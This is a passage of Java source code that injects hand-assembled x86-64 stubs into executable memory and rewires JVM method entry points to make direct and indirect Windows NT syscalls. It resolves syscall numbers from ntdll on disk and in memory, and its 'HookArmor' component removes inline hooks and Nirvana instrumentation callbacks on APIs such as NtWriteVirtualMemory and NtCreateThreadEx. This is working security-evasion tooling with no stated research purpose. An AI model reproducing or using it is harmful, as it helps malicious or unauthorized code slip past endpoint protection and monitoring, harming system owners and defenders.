                    for (int i = 0; i < savedPeb.length; i++) s.putByte(allocEntry + i, savedPeb[i]);
                    s.fullFence();
                }
                if (earlyPeb > 0x10000L && !hasOwnAgentPathArg())
                {
                    try
                    {
                        HookArmor.neutralize(s, earlyPeb, vm.ntdllBase, vm.kernel32Base, vm.jvmBase, false);
                    } catch (Throwable ignored) {}
                }

                byte[] allocBoot = buildNtAllocStub(ssnAlloc, argsBuf);
                byte[] saved = new byte[allocBoot.length];
                for (int i = 0; i < allocBoot.length; i++) saved[i] = s.getByte(allocEntry + i);
                for (int i = 0; i < allocBoot.length; i++) s.putByte(allocEntry + i, allocBoot[i]);
                s.fullFence();

                long rxPage;
                try
                {
                    s.putLong(allocPtr, 0L);
                    s.putLong(sizePtr, 4096L);
                    s.putLong(argsBuf, allocPtr);
                    s.putLong(argsBuf + 8L, sizePtr);
                    s.putLong(argsBuf + 16L, MEM_COMMIT | MEM_RESERVE);
                    s.putLong(argsBuf + 24L, PAGE_EXECUTE_READWRITE & 0xFFFFFFFFL);
                    rxPage = allocHolder();
                } finally
                {
                    for (int i = 0; i < saved.length; i++) s.putByte(allocEntry + i, saved[i]);
                    s.fullFence();
                }
                if (rxPage == 0L) return null;

                long aStub = rxPage;
                long pStub = rxPage + 0x100L;
                long cStub = rxPage + 0x200L;
                long bStub = rxPage + 0x300L;
                long aInterp = rxPage + 0x340L;
                long pInterp = rxPage + 0x380L;
                long cInterp = rxPage + 0x3C0L;
                long bInterp = rxPage + 0x400L;
                long rStub = rxPage + 0x440L;
                long rInterp = rxPage + 0x540L;
                writeBytesInit(s, aStub, allocBoot);
                writeBytesInit(s, pStub, buildNtProtectStub(ssnProtect, argsBuf));
                writeBytesInit(s, cStub, buildGenericCall12Stub(argsBuf));
                writeBytesInit(s, rStub, buildRawSyscall12Stub(argsBuf));

                writeBytesInit(s, bStub, new byte[]{
                    (byte) 0x65, 0x48, (byte) 0x8B, 0x04, 0x25, 0x60, 0, 0, 0, (byte) 0xC3
                });
                writeBytesInit(s, aInterp, buildZeroArgInterpStub(aStub));
                writeBytesInit(s, pInterp, buildZeroArgInterpStub(pStub));
                writeBytesInit(s, cInterp, buildZeroArgInterpStub(cStub));
                writeBytesInit(s, bInterp, buildZeroArgInterpStub(bStub));
                writeBytesInit(s, rInterp, buildZeroArgInterpStub(rStub));
                s.fullFence();

                byte[] snap = new byte[0x580];
                int snapAb = HookArmor.resolveArrayBase(s, false);
                if (snapAb <= 0 || !HookArmor.copyChunk(s, false, snapAb, rxPage, snap, snap.length))
                {
                    for (int i = 0; i < snap.length; i++) snap[i] = s.getByte(rxPage + i);
                }



                weldHolder(s, vm, mAlloc, aInterp, aStub);
                weldHolder(s, vm, mCall, cInterp, cStub);
                weldHolder(s, vm, mProt, pInterp, pStub);
                weldHolder(s, vm, mPeb, bInterp, bStub);
                weldHolder(s, vm, mSyscall, rInterp, rStub);
                s.fullFence();
                SYSCALL_WELDED = true;

                SyscallEngine eng = new SyscallEngine(
                        rxPage, snap, allocPtr, sizePtr, oldProtPtr, argsBuf,
                        aStub, pStub, cStub, bStub, rStub,
                        mAlloc, mCall, mProt, mPeb, mSyscall,
                        aInterp, cInterp, pInterp, bInterp, rInterp);

                if (earlyPeb > 0x10000L && !hasOwnAgentPathArg())
                {
                    try
                    {
                        HookArmor.verifyAndFallbackNirvana(s, eng, vm.ntdllBase);
                    } catch (Throwable ignored) {}
                }

                eng.protectInit(s, rxPage, 4096L, PAGE_EXECUTE_READ);
                transferred = true;
                return eng;
            } finally
            {
                if (!transferred)
                {
                    if (allocPtr != 0L) try { s.freeMemory(allocPtr); } catch (Throwable ignored) {}
                    if (sizePtr != 0L) try { s.freeMemory(sizePtr); } catch (Throwable ignored) {}
                    if (oldProtPtr != 0L) try { s.freeMemory(oldProtPtr); } catch (Throwable ignored) {}
                    if (argsBuf != 0L) try { s.freeMemory(argsBuf); } catch (Throwable ignored) {}
                }
            }
        }

        private static void weldHolder(Scaffold s, VmLayout vm, long method, long interpStub, long compStub)
        {
            markNoInlineNoJit(s, vm, method);
            if (vm.methodCodeOffset > 0L)
            {
                s.putLong(method + vm.methodCodeOffset, 0L);
            }
            s.putLong(method + vm.methodI2iEntryOffset, interpStub);
            s.putLong(method + vm.methodFromInterpretedEntryOffset, interpStub);
            s.putLong(method + vm.methodFromCompiledEntryOffset, compStub);
        }

        private static byte[] buildZeroArgInterpStub(long compStub)
        {
            ByteVec v = new ByteVec(40);
            v.emit(0x55);
            v.emit(0x48, 0x89, 0xE5);
            v.emit(0x48, 0x83, 0xE4, 0xF0);
            v.emit(0x48, 0x83, 0xEC, 0x20);
            v.emit(0x48, 0xB8); v.emit64(compStub);
            v.emit(0xFF, 0xD0);
            v.emit(0x48, 0x89, 0xEC);
            v.emit(0x5D);
            v.emit(0x59);
            v.emit(0x4C, 0x89, 0xEC);
            v.emit(0xFF, 0xE1);
            return v.toArray();
        }

        private static void markNoInlineNoJit(Scaffold s, VmLayout vm, long method)
        {
            if (method == 0L) return;
            if (vm.methodFlagsOffset >= 0L && vm.methodDontInline != 0)
            {
                byte fl = s.getByte(method + vm.methodFlagsOffset);
                if ((fl & vm.methodDontInline) == 0)
                {
                    s.putByte(method + vm.methodFlagsOffset, (byte) ((fl & ~vm.methodForceInline) | vm.methodDontInline));
                }
            }
            int acc = s.getInt(method + vm.methodAccessFlagsOffset);
            if ((acc & JVM_ACC_NO_JIT_MASK) != JVM_ACC_NO_JIT_MASK)
            {
                s.putInt(method + vm.methodAccessFlagsOffset, acc | JVM_ACC_NO_JIT_MASK);
            }
        }

        private static void writeBytesInit(Scaffold s, long addr, byte[] code)
        {
            int ab = HookArmor.resolveArrayBase(s, false);
            if (ab > 0 && (s.hasObjRw() || "netty-platform-dependent".equals(s.name)))
            {
                try
                {
                    s.copyMemory(code, (long) ab, null, addr, (long) code.length);
                    return;
                } catch (Throwable ignored) {}
            }
            for (int i = 0; i < code.length; i++) s.putByte(addr + i, code[i]);
        }

        private static int resolveSyscall(Scaffold s, long ntdllBase, String ntName)
        {

            try
            {
                String sysRoot = System.getenv("SystemRoot");
                if (sysRoot == null || sysRoot.isEmpty()) sysRoot = "C:\\Windows";
                byte[] disk = Files.readAllBytes(Path.of(sysRoot, "System32", "ntdll" + dllSuffix()));
                int rva = findExportRvaDisk(disk, ntName);
                if (rva > 0)
                {
                    int fo = rvaToFileOffDisk(disk, rva);
                    if (fo > 0 && fo + 16 <= disk.length
                            && (disk[fo] & 0xFF) == 0x4C && (disk[fo + 1] & 0xFF) == 0x8B
                            && (disk[fo + 2] & 0xFF) == 0xD1 && (disk[fo + 3] & 0xFF) == 0xB8)
                    {
                        return (disk[fo + 4] & 0xFF)
                                | ((disk[fo + 5] & 0xFF) << 8)
                                | ((disk[fo + 6] & 0xFF) << 16)
                                | ((disk[fo + 7] & 0xFF) << 24);
                    }
                }
            } catch (Throwable ignored) {}
            if (ntdllBase != 0L)
            {
                long addr = lookupExport(s, ntdllBase, ntName);
                if (addr != 0L)
                {
                    if ((s.getByte(addr) & 0xFF) == 0x4C && (s.getByte(addr + 1) & 0xFF) == 0x8B
                            && (s.getByte(addr + 2) & 0xFF) == 0xD1 && (s.getByte(addr + 3) & 0xFF) == 0xB8)
                    {
                        return s.getInt(addr + 4L);
                    }

                    for (int idx = 1; idx <= 32; idx++)
                    {
                        long down = addr + (long) idx * 32L;
                        if ((s.getByte(down) & 0xFF) == 0x4C && (s.getByte(down + 1) & 0xFF) == 0x8B
                                && (s.getByte(down + 2) & 0xFF) == 0xD1 && (s.getByte(down + 3) & 0xFF) == 0xB8)
                        {
                            int ssn = s.getInt(down + 4L) - idx;
                            if (ssn >= 0 && ssn < 0x1000) return ssn;
                        }
                        long up = addr - (long) idx * 32L;
                        if (up > ntdllBase
                                && (s.getByte(up) & 0xFF) == 0x4C && (s.getByte(up + 1) & 0xFF) == 0x8B
                                && (s.getByte(up + 2) & 0xFF) == 0xD1 && (s.getByte(up + 3) & 0xFF) == 0xB8)
                        {
                            int ssn = s.getInt(up + 4L) + idx;
                            if (ssn >= 0 && ssn < 0x1000) return ssn;
                        }
                    }
                }
            }
            return -1;
        }

        private static int u16d(byte[] b, int o) { return (b[o] & 0xFF) | ((b[o + 1] & 0xFF) << 8); }
        private static int u32d(byte[] b, int o)
        {
            return (b[o] & 0xFF) | ((b[o + 1] & 0xFF) << 8)
                    | ((b[o + 2] & 0xFF) << 16) | ((b[o + 3] & 0xFF) << 24);
        }
        private static int rvaToFileOffDisk(byte[] pe, int rva)
        {
            if (pe == null || pe.length < 0x40 || rva < 0) return -1;
            int lf = u32d(pe, 0x3C);
            if (lf < 0 || lf + 24 > pe.length) return -1;
            int n = u16d(pe, lf + 6);
            int optSz = u16d(pe, lf + 20);
            int so = lf + 24 + optSz;
            if (optSz < 0 || so < 0) return -1;
            for (int i = 0; i < n && so + 40 <= pe.length; i++, so += 40)
            {
                int va = u32d(pe, so + 12);
                int fsz = u32d(pe, so + 16);
                int fptr = u32d(pe, so + 20);
                if (fsz > 0 && fptr >= 0 && va >= 0 && rva >= va && (rva - va) < fsz)
                {
                    int off = fptr + (rva - va);
                    if (off >= 0 && off < pe.length) return off;
                }
            }
            return -1;
        }
        private static int findExportRvaDisk(byte[] pe, String name)
        {
            if (pe == null || pe.length < 0x40 || name == null) return 0;
            int lf = u32d(pe, 0x3C);
            if (lf < 0 || lf + 24 + 116 > pe.length) return 0;
            int expRva = u32d(pe, lf + 24 + 112);
            if (expRva == 0) return 0;
            int exp = rvaToFileOffDisk(pe, expRva);
            if (exp < 0 || exp + 40 > pe.length) return 0;
            int numNames = u32d(pe, exp + 24);
            int at = rvaToFileOffDisk(pe, u32d(pe, exp + 28));
            int nt = rvaToFileOffDisk(pe, u32d(pe, exp + 32));
            int ot = rvaToFileOffDisk(pe, u32d(pe, exp + 36));
            if (numNames < 0 || numNames > 65536 || at < 0 || nt < 0 || ot < 0) return 0;
            for (int i = 0; i < numNames; i++)
            {
                if (nt + i * 4 + 4 > pe.length || ot + i * 2 + 2 > pe.length) break;
                int no = rvaToFileOffDisk(pe, u32d(pe, nt + i * 4));
                if (no < 0) continue;
                int end = no;
                while (end < pe.length && pe[end] != 0) end++;
                if (new String(pe, no, end - no, StandardCharsets.US_ASCII).equals(name))
                {
                    int ord = u16d(pe, ot + i * 2);
                    int slot = at + ord * 4;
                    if (slot < 0 || slot + 4 > pe.length) return 0;
                    return u32d(pe, slot);
                }
            }
            return 0;
        }

        private static byte[] buildNtAllocStub(int ssn, long argsBuf)
        {
            ByteVec v = new ByteVec(128);
            v.emit(0x48, 0x83, 0xEC, 0x48);
            v.emit(0x48, 0xB8); v.emit64(argsBuf);
            v.emit(0x48, 0x8B, 0x50, 0x00);
            v.emit(0x45, 0x31, 0xC0);
            v.emit(0x4C, 0x8B, 0x48, 0x08);
            v.emit(0x48, 0x8B, 0x48, 0x10);
            v.emit(0x48, 0x89, 0x4C, 0x24, 0x28);
            v.emit(0x48, 0x8B, 0x48, 0x18);
            v.emit(0x48, 0x89, 0x4C, 0x24, 0x30);
            v.emit(0x48, 0xC7, 0xC1, 0xFF, 0xFF, 0xFF, 0xFF);
            v.emit(0x49, 0x89, 0xCA);
            v.emit(0xB8); v.emit32(ssn);
            v.emit(0x0F, 0x05);
            v.emit(0x85, 0xC0);
            v.emit(0x78, 0x15);
            v.emit(0x48, 0xB8); v.emit64(argsBuf);
            v.emit(0x48, 0x8B, 0x00);
            v.emit(0x48, 0x8B, 0x00);
            v.emit(0x48, 0x83, 0xC4, 0x48);
            v.emit(0xC3);
            v.emit(0x31, 0xC0);
            v.emit(0x48, 0x83, 0xC4, 0x48);
            v.emit(0xC3);
            return v.toArray();
        }

        private static byte[] buildNtProtectStub(int ssn, long argsBuf)
        {
            ByteVec v = new ByteVec(96);
            v.emit(0x48, 0x83, 0xEC, 0x38);
            v.emit(0x48, 0xB8); v.emit64(argsBuf);
            v.emit(0x48, 0x8B, 0x50, 0x00);
            v.emit(0x4C, 0x8B, 0x40, 0x08);
            v.emit(0x44, 0x8B, 0x48, 0x10);
            v.emit(0x48, 0x8B, 0x48, 0x18);
            v.emit(0x48, 0x89, 0x4C, 0x24, 0x28);
            v.emit(0x48, 0xC7, 0xC1, 0xFF, 0xFF, 0xFF, 0xFF);
            v.emit(0x49, 0x89, 0xCA);
            v.emit(0xB8); v.emit32(ssn);
            v.emit(0x0F, 0x05);
            v.emit(0x48, 0x63, 0xC0);
            v.emit(0x48, 0x83, 0xC4, 0x38);
            v.emit(0xC3);
            return v.toArray();
        }

        private static byte[] buildGenericCall12Stub(long argsBuf)
        {
            ByteVec v = new ByteVec(160);
            v.emit(0x48, 0x83, 0xEC, 0x78);
            v.emit(0x48, 0xB8); v.emit64(argsBuf);
            for (int off = 0x28; off <= 0x60; off += 8)
            {
                v.emit(0x4C, 0x8B, 0x58, off);
                v.emit(0x4C, 0x89, 0x5C, 0x24, off - 8);
            }
            v.emit(0x48, 0x8B, 0x48, 0x08);
            v.emit(0x48, 0x8B, 0x50, 0x10);
            v.emit(0x4C, 0x8B, 0x40, 0x18);
            v.emit(0x4C, 0x8B, 0x48, 0x20);
            v.emit(0x48, 0x8B, 0x00);
            v.emit(0xFF, 0xD0);
            v.emit(0x48, 0x83, 0xC4, 0x78);
            v.emit(0xC3);
            return v.toArray();
        }

        private static long findNtdllSyscallGadget(Scaffold s, long ntdllBase)
        {
            if (s == null || ntdllBase == 0L) return 0L;
            if ((s.getByte(ntdllBase) & 0xFF) != 0x4D || (s.getByte(ntdllBase + 1L) & 0xFF) != 0x5A) return 0L;
            int eLfanew = s.getInt(ntdllBase + 0x3CL);
            if (eLfanew <= 0 || eLfanew >= 0x1000) return 0L;
            if (s.getInt(ntdllBase + eLfanew) != 0x00004550) return 0L;
            long opt = ntdllBase + eLfanew + 24L;
            int magic = (s.getByte(opt) & 0xFF) | ((s.getByte(opt + 1L) & 0xFF) << 8);
            if (magic != 0x020B) return 0L;
            int expRva = s.getInt(opt + 112L);
            int expSize = s.getInt(opt + 116L);
            if (expRva <= 0) return 0L;
            long exp = ntdllBase + (expRva & 0xFFFFFFFFL);
            int numNames = s.getInt(exp + 24L);
            int atRva = s.getInt(exp + 28L);
            int ntRva = s.getInt(exp + 32L);
            int otRva = s.getInt(exp + 36L);
            if (numNames <= 0 || numNames > 65536 || atRva <= 0 || ntRva <= 0 || otRva <= 0) return 0L;
            long at = ntdllBase + (atRva & 0xFFFFFFFFL);
            long nt = ntdllBase + (ntRva & 0xFFFFFFFFL);
            long ot = ntdllBase + (otRva & 0xFFFFFFFFL);
            long fallback = 0L;
            for (int i = 0; i < numNames; i++)
            {
                int nameRva = s.getInt(nt + (long) i * 4L);
                if (nameRva <= 0) continue;
                long nameAddr = ntdllBase + (nameRva & 0xFFFFFFFFL);
                int c0 = s.getByte(nameAddr) & 0xFF;
                int c1 = s.getByte(nameAddr + 1L) & 0xFF;
                if (!((c0 == 'Z' && c1 == 'w') || (c0 == 'N' && c1 == 't'))) continue;
                int ord = (s.getByte(ot + (long) i * 2L) & 0xFF) | ((s.getByte(ot + (long) i * 2L + 1L) & 0xFF) << 8);
                int fnRva = s.getInt(at + (long) ord * 4L);
                if (fnRva <= 0x1000 || (fnRva >= expRva && fnRva < expRva + expSize)) continue;
                long fnAddr = ntdllBase + (fnRva & 0xFFFFFFFFL);
                boolean cleanPrologue = (s.getByte(fnAddr) & 0xFF) == 0x4C
                        && (s.getByte(fnAddr + 1L) & 0xFF) == 0x8B
                        && (s.getByte(fnAddr + 2L) & 0xFF) == 0xD1
                        && (s.getByte(fnAddr + 3L) & 0xFF) == 0xB8
                        && s.getByte(fnAddr + 6L) == 0
                        && s.getByte(fnAddr + 7L) == 0;
                if (cleanPrologue)
                {
                    for (int off = 8; off <= 28; off++)
                    {
                        if ((s.getByte(fnAddr + off) & 0xFF) == 0x0F
                                && (s.getByte(fnAddr + off + 1L) & 0xFF) == 0x05
                                && (s.getByte(fnAddr + off + 2L) & 0xFF) == 0xC3)
                        {
                            return fnAddr + off;
                        }
                    }
                }
                else if (fallback == 0L)
                {
                    for (int off = 14; off <= 28; off++)
                    {
                        if ((s.getByte(fnAddr + off) & 0xFF) == 0x0F
                                && (s.getByte(fnAddr + off + 1L) & 0xFF) == 0x05
                                && (s.getByte(fnAddr + off + 2L) & 0xFF) == 0xC3)
                        {
                            fallback = fnAddr + off;
                            break;
                        }
                    }
                }
            }
            return fallback;
        }

        private static byte[] buildRawSyscall12Stub(long argsBuf)
        {
            byte[] b = new byte[256];
            int p = 0;

            b[p++] = 0x48; b[p++] = (byte) 0x83; b[p++] = (byte) 0xEC; b[p++] = 0x78;

            b[p++] = 0x48; b[p++] = (byte) 0xB8;
            for (int i = 0; i < 8; i++) b[p++] = (byte) ((argsBuf >>> (i * 8)) & 0xFFL);

            b[p++] = 0x48; b[p++] = (byte) 0x83; b[p++] = 0x78; b[p++] = 0x68; b[p++] = 0x00;

            b[p++] = 0x75;
            int jnePatch = p++;


            for (int off = 0x28; off <= 0x60; off += 8)
            {
                b[p++] = 0x4C; b[p++] = (byte) 0x8B; b[p++] = 0x58; b[p++] = (byte) off;
                b[p++] = 0x4C; b[p++] = (byte) 0x89; b[p++] = 0x5C; b[p++] = 0x24; b[p++] = (byte) off;
            }
            b[p++] = 0x48; b[p++] = (byte) 0x8B; b[p++] = 0x48; b[p++] = 0x08;
            b[p++] = 0x48; b[p++] = (byte) 0x8B; b[p++] = 0x50; b[p++] = 0x10;
            b[p++] = 0x4C; b[p++] = (byte) 0x8B; b[p++] = 0x40; b[p++] = 0x18;
            b[p++] = 0x4C; b[p++] = (byte) 0x8B; b[p++] = 0x48; b[p++] = 0x20;
            b[p++] = 0x49; b[p++] = (byte) 0x89; b[p++] = (byte) 0xCA;
            b[p++] = (byte) 0x8B; b[p++] = 0x00;
            b[p++] = 0x0F; b[p++] = 0x05;

            b[p++] = (byte) 0xEB;
            int jmpDonePatch = p++;


            b[jnePatch] = (byte) (p - (jnePatch + 1));
            for (int off = 0x28; off <= 0x60; off += 8)
            {
                b[p++] = 0x4C; b[p++] = (byte) 0x8B; b[p++] = 0x58; b[p++] = (byte) off;
                b[p++] = 0x4C; b[p++] = (byte) 0x89; b[p++] = 0x5C; b[p++] = 0x24; b[p++] = (byte) (off - 8);
            }
            b[p++] = 0x48; b[p++] = (byte) 0x8B; b[p++] = 0x48; b[p++] = 0x08;
            b[p++] = 0x48; b[p++] = (byte) 0x8B; b[p++] = 0x50; b[p++] = 0x10;
            b[p++] = 0x4C; b[p++] = (byte) 0x8B; b[p++] = 0x40; b[p++] = 0x18;
            b[p++] = 0x4C; b[p++] = (byte) 0x8B; b[p++] = 0x48; b[p++] = 0x20;
            b[p++] = 0x4C; b[p++] = (byte) 0x8B; b[p++] = 0x58; b[p++] = 0x68;
            b[p++] = 0x49; b[p++] = (byte) 0x89; b[p++] = (byte) 0xCA;
            b[p++] = (byte) 0x8B; b[p++] = 0x00;
            b[p++] = 0x41; b[p++] = (byte) 0xFF; b[p++] = (byte) 0xD3;


            b[jmpDonePatch] = (byte) (p - (jmpDonePatch + 1));
            b[p++] = 0x48; b[p++] = 0x63; b[p++] = (byte) 0xC0;
            b[p++] = 0x48; b[p++] = (byte) 0x83; b[p++] = (byte) 0xC4; b[p++] = 0x78;
            b[p++] = (byte) 0xC3;
            byte[] out = new byte[p];
            System.arraycopy(b, 0, out, 0, p);
            return out;
        }

        synchronized long allocProtInit(Scaffold s, long size, int prot)
        {
            s.putLong(allocPtr, 0L);
            s.putLong(sizePtr, size);
            s.putLong(argsBuf, allocPtr);
            s.putLong(argsBuf + 8L, sizePtr);
            s.putLong(argsBuf + 16L, MEM_COMMIT | MEM_RESERVE);
            s.putLong(argsBuf + 24L, prot & 0xFFFFFFFFL);
            return allocHolder();
        }

        synchronized int protectInit(Scaffold s, long base, long size, int prot)
        {
            s.putLong(allocPtr, base);
            s.putLong(sizePtr, size);
            s.putLong(argsBuf, allocPtr);
            s.putLong(argsBuf + 8L, sizePtr);
            s.putLong(argsBuf + 16L, prot & 0xFFFFFFFFL);
            s.putLong(argsBuf + 24L, oldProtPtr);
            return (int) protectHolder();
        }

        synchronized long invokeInit(Scaffold s, long fn, long a1, long a2, long a3, long a4)
        {
            s.putLong(argsBuf, fn);
            s.putLong(argsBuf + 8L, a1);
            s.putLong(argsBuf + 16L, a2);
            s.putLong(argsBuf + 24L, a3);
            s.putLong(argsBuf + 32L, a4);
            return callHolder();
        }

        synchronized long getPebDirect()
        {
            int rev = HOLDER_REVERT_EPOCH.get();
            long ret = pebHolder();
            if (HOLDER_REVERT_EPOCH.get() != rev && SYSCALL != null && !Boolean.TRUE.equals(IN_VERIFY_STUBS.get()))
            {
                verifyStubLocks();
                ret = pebHolder();
            }
            return ret;
        }

        synchronized long allocProtDirect(long size, int prot)
        {
            directPutLong(allocPtr, 0L);
            directPutLong(sizePtr, size);
            directPutLong(argsBuf, allocPtr);
            directPutLong(argsBuf + 8L, sizePtr);
            directPutLong(argsBuf + 16L, MEM_COMMIT | MEM_RESERVE);
            directPutLong(argsBuf + 24L, prot & 0xFFFFFFFFL);
            int rev = HOLDER_REVERT_EPOCH.get();
            long ret = allocHolder();
            if (HOLDER_REVERT_EPOCH.get() != rev && SYSCALL != null && !Boolean.TRUE.equals(IN_VERIFY_STUBS.get()))
            {
                verifyStubLocks();
                ret = allocHolder();
            }
            return ret;
        }

        synchronized int protectDirect(long base, long size, int prot)
        {
            directPutLong(allocPtr, base);
            directPutLong(sizePtr, size);
            directPutLong(argsBuf, allocPtr);
            directPutLong(argsBuf + 8L, sizePtr);
            directPutLong(argsBuf + 16L, prot & 0xFFFFFFFFL);
            directPutLong(argsBuf + 24L, oldProtPtr);
            int rev = HOLDER_REVERT_EPOCH.get();
            long ret = protectHolder();
            if (HOLDER_REVERT_EPOCH.get() != rev && SYSCALL != null && !Boolean.TRUE.equals(IN_VERIFY_STUBS.get()))
            {
                verifyStubLocks();
                ret = protectHolder();
            }
            return (int) ret;
        }

        synchronized long invokeDirect(long fn, long a1, long a2, long a3, long a4)
        {
            directPutLong(argsBuf, fn);
            directPutLong(argsBuf + 8L, a1);
            directPutLong(argsBuf + 16L, a2);
            directPutLong(argsBuf + 24L, a3);
            directPutLong(argsBuf + 32L, a4);
            for (int off = 0x28; off <= 0x60; off += 8) directPutLong(argsBuf + off, 0L);
            int rev = HOLDER_REVERT_EPOCH.get();
            long ret = callHolder();
            if (HOLDER_REVERT_EPOCH.get() != rev && SYSCALL != null && !Boolean.TRUE.equals(IN_VERIFY_STUBS.get()))
            {
                verifyStubLocks();
                ret = callHolder();
            }
            return ret;
        }

        synchronized long invokeDirectVar(long fn, long[] args)
        {
            directPutLong(argsBuf, fn);
            for (int i = 0; i < 12; i++)
            {
                directPutLong(argsBuf + 8L + (long) i * 8L, (args != null && i < args.length) ? args[i] : 0L);
            }
            int rev = HOLDER_REVERT_EPOCH.get();
            long ret = callHolder();
            if (HOLDER_REVERT_EPOCH.get() != rev && SYSCALL != null && !Boolean.TRUE.equals(IN_VERIFY_STUBS.get()))
            {
                verifyStubLocks();
                ret = callHolder();
            }
            return ret;
        }

        synchronized int syscallDirect(int ssn, long[] args)
        {
            directPutLong(argsBuf, ssn & 0xFFFFFFFFL);
            for (int i = 0; i < 12; i++)
            {
                directPutLong(argsBuf + 8L + (long) i * 8L, (args != null && i < args.length) ? args[i] : 0L);
            }
            directPutLong(argsBuf + 0x68L, 0L);
            int rev = HOLDER_REVERT_EPOCH.get();
            long ret = syscallHolder();
            if (HOLDER_REVERT_EPOCH.get() != rev && SYSCALL != null && !Boolean.TRUE.equals(IN_VERIFY_STUBS.get()))
            {
                verifyStubLocks();
                ret = syscallHolder();
            }
            return (int) ret;
        }

        synchronized int indirectSyscallDirect(int ssn, long gadget, long[] args)
        {
            directPutLong(argsBuf, ssn & 0xFFFFFFFFL);
            for (int i = 0; i < 12; i++)
            {
                directPutLong(argsBuf + 8L + (long) i * 8L, (args != null && i < args.length) ? args[i] : 0L);
            }
            directPutLong(argsBuf + 0x68L, gadget);
            int rev = HOLDER_REVERT_EPOCH.get();
            long ret = syscallHolder();
            if (HOLDER_REVERT_EPOCH.get() != rev && SYSCALL != null && !Boolean.TRUE.equals(IN_VERIFY_STUBS.get()))
            {
                verifyStubLocks();
                ret = syscallHolder();
            }
            return (int) ret;
        }
    }

    private static final class HeapApi
    {
        final long processHeap;
        final long rtlAlloc;
        final long rtlReAlloc;
        final long rtlFree;
        final long rtlSize;

        private HeapApi(long processHeap, long rtlAlloc, long rtlReAlloc, long rtlFree, long rtlSize)
        {
            this.processHeap = processHeap;
            this.rtlAlloc = rtlAlloc;
            this.rtlReAlloc = rtlReAlloc;
            this.rtlFree = rtlFree;
            this.rtlSize = rtlSize;
        }

        static HeapApi tryInit(Scaffold s, VmLayout vm, SyscallEngine sys)
        {
            long peb = sys.getPebDirect();
            if (peb <= 0x10000L) return null;
            long ntdll = vm.ntdllBase;
            if (ntdll <= 0x10000L)
            {
                long ldr = s.getLong(peb + 0x18L);
                if (ldr > 0x10000L)
                {
                    long head = ldr + 0x20L;
                    long cur = s.getLong(head);
                    String target = "ntdll" + dllSuffix();
                    for (int i = 0; i < 64 && cur > 0x10000L && cur != head; i++)
                    {
                        int lenBytes = s.getShort(cur + 0x48L) & 0xFFFF;
                        long bufPtr = s.getLong(cur + 0x50L);
                        long dllBase = s.getLong(cur + 0x20L);
                        if (dllBase > 0x10000L && lenBytes == target.length() * 2 && bufPtr > 0x10000L)
                        {
                            boolean eq = true;
                            for (int k = 0; k < target.length(); k++)
                            {
                                char ch = Character.toLowerCase((char) s.getShort(bufPtr + (long) k * 2L));
                                if (ch != target.charAt(k)) { eq = false; break; }
                            }
                            if (eq) { ntdll = dllBase; break; }
                        }
                        cur = s.getLong(cur);
                    }
                }
            }
            if (ntdll <= 0x10000L) return null;
            long heap = s.getLong(peb + 0x30L);
            long allocFn = lookupExport(s, ntdll, "RtlAllocateHeap");
            long reAllocFn = lookupExport(s, ntdll, "RtlReAllocateHeap");
            long freeFn = lookupExport(s, ntdll, "RtlFreeHeap");
            long sizeFn = lookupExport(s, ntdll, "RtlSizeHeap");
            if (heap > 0x10000L && allocFn != 0L && freeFn != 0L)
            {
                return new HeapApi(heap, allocFn, reAllocFn, freeFn, sizeFn);
            }
            return null;
        }
    }










    private static final String OWN_AGENT_KEY_MARKER = "=lt7x9k2m4v8p1z3w6bsgy47a9c2e5";

    static final boolean hasOwnAgentPathArg()
    {
        try
        {
            for (String s : java.lang.management.ManagementFactory.getRuntimeMXBean().getInputArguments())
            {
                if (s != null && s.regionMatches(true, 0, "-agentpath:", 0, 11))
                {
                    int idx = s.indexOf(OWN_AGENT_KEY_MARKER);
                    if (idx > 11)
                    {
                        int end = idx + OWN_AGENT_KEY_MARKER.length();
                        if (end == s.length() || s.charAt(end) == '|')
                        {
                            return true;
                        }
                    }
                }
            }
        } catch (Throwable ignored) {}
        return false;
    }

    public static final int neutralizeInlineHooks()
    {
        if (hasOwnAgentPathArg()) return 0;
        VmLayout vm = VM;
        if (vm == null) return 0;
        long peb = getPeb();
        if (peb <= 0x10000L) return 0;
        boolean useDirect = X64_STUBS_INSTALLED;
        Scaffold sc = SCAFFOLD;
        if (!useDirect && sc == null) return 0;
        try
        {
            return HookArmor.neutralize(sc, peb, vm.ntdllBase, vm.kernel32Base, vm.jvmBase, useDirect);
        } catch (Throwable ignored)
        {
            return 0;
        }
    }

    private static final class HookArmor
    {
        private static final int IMAGE_SCN_MEM_EXECUTE = 0x20000000;
        private static final int IMAGE_SCN_MEM_WRITE   = 0x80000000;
        private static final long MINHOOK_HDR_SZ       = 0x18L;
        private static final long MINHOOK_SLOT_SZ      = 0x40L;
        private static final long MINHOOK_MAX_TRAMP    = 50L;
        private static final long MAX_REL32_ABS        = 0x7FFF0000L;
        private static final int STATUS_ACCESS_DENIED  = 0xC0000022;


        private static final byte[] NIRVANA_BRIDGE_SIG = {
            0x41, 0x52, (byte) 0x9C, 0x51, 0x41, 0x53, 0x44, (byte) 0x8B, 0x1D
        };

        private static final String[] NTDLL_EXPORTS = {
            "NtProtectVirtualMemory", "NtWriteVirtualMemory", "NtAllocateVirtualMemory",
            "NtAllocateVirtualMemoryEx", "NtMapViewOfSection", "NtMapViewOfSectionEx",
            "NtCreateThreadEx", "NtCreateThread", "NtQueueApcThread", "NtQueueApcThreadEx",
            "NtCreateUserProcess", "NtTerminateProcess", "RtlExitUserProcess", "LdrLoadDll",
            "LdrGetProcedureAddressForCaller", "NtCreateSection", "NtCreateSectionEx",
            "NtOpenSection", "RtlCreateHeap", "NtSetContextThread", "NtSuspendThread",
            "NtTerminateThread", "NtSuspendProcess", "NtSetInformationProcess",
            "RtlAddVectoredExceptionHandler", "RtlAddVectoredContinueHandler",
            "TpAllocWork", "TpAllocTimer", "TpAllocWait"
        };
        private static final String[] K32_EXPORTS = {
            "VirtualProtect", "VirtualProtectEx", "VirtualAlloc", "VirtualAllocEx",
            "ExitProcess", "TerminateProcess", "WriteProcessMemory"
        };
        private static final String[] KBASE_EXPORTS = {
            "VirtualAlloc2", "MapViewOfFileEx", "HeapCreate", "GetProcAddress"
        };
        private static final String[] USER32_EXPORTS = {
            "CreateWindowExW", "CreateWindowExA", "SetParent", "SetWindowLongPtrW", "SetWindowLongPtrA"
        };
        private static final String[] JVM_EXPORTS = {
            "JVM_Halt", "JVM_DefineClass", "JVM_DefineClassWithSource",
            "JVM_DefineClassWithSourceCond", "JVM_LookupDefineClass"
        };
        private static final String[] JAVA_EXPORTS = {
            "Java_java_lang_ClassLoader_defineClass0"
        };
